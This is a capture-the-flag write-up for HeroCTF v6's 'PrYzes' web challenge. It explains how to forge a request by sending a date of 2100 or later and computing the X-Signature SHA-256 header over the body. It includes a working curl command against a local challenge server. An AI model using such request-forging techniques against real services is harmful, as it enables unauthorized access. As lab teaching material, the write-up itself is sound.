# PrYzes

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DF0222AAF9AC5C2B`
> Repository: HeroCTF/HeroCTF_v6
> Original path: Web/PrYzes/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Web/PrYzes/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** HeroCTF V 6
**Difficulty:** 

## Description

A Python enthusiast created a website to distribute prizes, but currently, you are unable to claim them. Discover a method to successfully claim a prize and obtain the flag! Format : <REDACTED_FLAG> Author : xanhacks

## Concept

A Python enthusiast created a website to distribute prizes, but currently, you are unable to claim them. Discover a method to successfully claim a prize and obtain the flag! Format : <REDACTED_FLAG> Author : xanhacks

## Objective

Reproduce the documented solution for PrYzes and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write Up

## Tools

curl, python

## Phases

### analysis: Write Up

To solve the challenge you need to validate two things: 1. The date is geater than 2100 (if date_obj.year >= 2100:) 2. A X-Signature HTTP header must be present with the sha256sum of the request body (expected_signature = compute_sha256(json_data)) You can solve this challenge with a simple curl command:

```bash
export DATA='{"date": "01/01/2100"}';
curl 'http://127.0.0.1:5000/api/prizes' -d "$DATA" -H 'Content-Type: application/json' -H "X-Signature: $(echo -n $DATA|sha256sum|cut -d' ' -f1)"
{"message":"<REDACTED_FLAG>"}
```

## Source

- Repository: `HeroCTF/HeroCTF_v6`
- Path: `Web/PrYzes/README.md`
- Commit: `2908eb81a8677da569a6a6b0007de8afcda3de20`
- URL: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Web/PrYzes/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
